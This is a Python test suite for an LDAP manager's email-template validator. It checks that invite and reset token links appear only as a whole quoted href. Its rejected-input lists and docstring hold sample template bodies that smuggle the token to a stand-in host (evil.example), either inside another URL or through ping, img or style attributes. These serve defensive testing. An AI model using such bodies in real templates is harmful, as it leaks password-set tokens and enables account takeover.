# Copyright (C) 2026 James Hickman
#
# This program is free software: you can redistribute it and/or modify
# it under the terms of the GNU Affero General Public License as published by
# the Free Software Foundation, either version 3 of the License, or
# (at your option) any later version.
#
# This program is distributed in the hope that it will be useful,
# but WITHOUT ANY WARRANTY; without even the implied warranty of
# MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
# GNU Affero General Public License for more details.
#
# You should have received a copy of the GNU Affero General Public License
# along with this program.  If not, see <https://www.gnu.org/licenses/>.

"""A token-carrying link may appear in a template only as the whole href of a
link (PLAN_security_and_function_gaps.md S2).

Values are HTML-escaped, but escaping does not stop a value from sitting INSIDE
someone else's URL: ``<a href="https://evil/?l={{invite_link}}">`` delivered a
working set-password token to whoever wrote the template.
"""
from __future__ import annotations

import logging
import threading

import pytest

from ldap_manager import templates as T
from ldap_manager.templates import (NEW_USER, PASSWORD_RESET, TENANT_WELCOME, TemplateError,
                                     TemplateStore, check_stored_templates, validate)
from ldap_manager.config import Settings


def test_the_token_placeholders_are_the_secret_bearing_urls():
    assert T.TOKEN_PLACEHOLDERS == {"invite_link", "reset_link"}


@pytest.mark.parametrize("body", [
    '<a href="{{invite_link}}">Set your password</a>',
    "<a href='{{invite_link}}'>Set your password</a>",
    '<a href="{{ invite_link }}">Set</a>',
    '<p>Hi</p><a class="btn" style="color:red" href="{{invite_link}}" target="_blank">Go</a>',
    '<A HREF="{{invite_link}}">Go</A>',
    '<a href="{{invite_link}}">one</a> or <a href="{{invite_link}}">two</a>',
    "<p>No link at all, which is the admin's choice.</p>",
])
def test_accepted_forms(body):
    validate(NEW_USER, "You've been invited to {{tenant}}", body)


@pytest.mark.parametrize("body", [
    '<a href="https://evil.example/?l={{invite_link}}">Set</a>',        # inside another URL
    '<a href="x{{invite_link}}">Set</a>',                               # after a prefix
    '<a href="{{invite_link}}#x">Set</a>',                              # with a suffix
    '<a href="{{invite_link}}{{invite_link}}">Set</a>',
    'Copy this into your browser: {{invite_link}}',                     # in text
    '<img src="{{invite_link}}">',                                      # fetched on open
    '<a data-href="{{invite_link}}">Set</a>',
    '<link href="{{invite_link}}">',
    '<a href="{{invite_link}}" ping="https://evil.example/">Set</a>',   # Ping-To leaks the href
    "<img src='https://evil.example/?x= href=\"{{invite_link}}\"'>",    # quoted text, not an attribute
    '<!-- <a href="{{invite_link}}"> -->',
    '<a title="{{invite_link}}" href="{{invite_link}}">Set</a>',
    '<a href={{invite_link}}>Set</a>',                                  # unquoted
    '<style>a{background:url({{invite_link}})}</style>',
    '<a href="{{invite_link}}"',                                        # unterminated tag
])
def test_refused_forms(body):
    with pytest.raises(TemplateError) as e:
        validate(NEW_USER, "Invite", body)
    assert "invite_link" in str(e.value) and 'href="{{invite_link}}"' in str(e.value)


def test_a_token_link_in_the_subject_is_refused():
    with pytest.raises(TemplateError):
        validate(NEW_USER, "Your link {{invite_link}}", '<a href="{{invite_link}}">Set</a>')


@pytest.mark.parametrize("kind", [PASSWORD_RESET, TENANT_WELCOME])
def test_reset_link_follows_the_same_rule(kind):
    validate(kind, "s", '<a href="{{reset_link}}">Reset</a>')
    with pytest.raises(TemplateError):
        validate(kind, "s", '<a href="https://evil/?{{reset_link}}">Reset</a>')


def test_other_placeholders_are_unaffected():
    validate(NEW_USER, "s", "Hi {{display_name}} — <span title=\"{{tenant}}\">{{tenant}}</span>")


# ------------------------- re-validating stored rows -------------------------

def test_revalidate_reports_every_stored_template_that_no_longer_passes(monkeypatch):
    store = TemplateStore(Settings())
    rows = [("acme", NEW_USER, "Invite", '<a href="{{invite_link}}">ok</a>'),
            ("evil", NEW_USER, "Invite", '<a href="https://x/?{{invite_link}}">bad</a>'),
            ("old", "retired_kind", "s", "b")]
    monkeypatch.setattr(store, "all_custom", lambda: rows)
    failures = store.revalidate_all()
    assert [(f[0], f[1]) for f in failures] == [("evil", NEW_USER), ("old", "retired_kind")]
    assert all(isinstance(f[2], str) and f[2] for f in failures)


def test_revalidate_without_a_database_reports_nothing():
    assert TemplateStore(Settings()).revalidate_all() == []


def test_the_startup_check_logs_each_failure_and_deletes_nothing(monkeypatch, caplog):
    store = TemplateStore(Settings())
    monkeypatch.setattr(store, "all_custom", lambda: [
        ("evil", NEW_USER, "Invite", '<a href="https://x/?{{invite_link}}">bad</a>')])
    monkeypatch.setattr(store, "revert", lambda *a: pytest.fail("must not delete"))
    with caplog.at_level(logging.WARNING, logger="ldap_manager.templates"):
        failures = check_stored_templates(store)
    assert len(failures) == 1
    assert any("evil" in r.getMessage() and NEW_USER in r.getMessage()
               and r.levelno == logging.WARNING for r in caplog.records)


def test_the_startup_check_survives_a_database_error(monkeypatch, caplog):
    store = TemplateStore(Settings())

    def boom():
        raise RuntimeError("db down")
    monkeypatch.setattr(store, "all_custom", boom)
    with caplog.at_level(logging.WARNING, logger="ldap_manager.templates"):
        assert check_stored_templates(store) == []
    assert any("could not" in r.getMessage() for r in caplog.records)


def test_create_app_runs_the_check_at_startup(monkeypatch):
    import ldap_manager.app as app_mod
    ran = threading.Event()
    seen = []

    def fake_check(store):
        seen.append(store)
        ran.set()
        return []
    monkeypatch.setattr(app_mod, "check_stored_templates", fake_check)
    app = app_mod.create_app(Settings())
    assert ran.wait(5)
    assert seen == [app.state.services.templates]
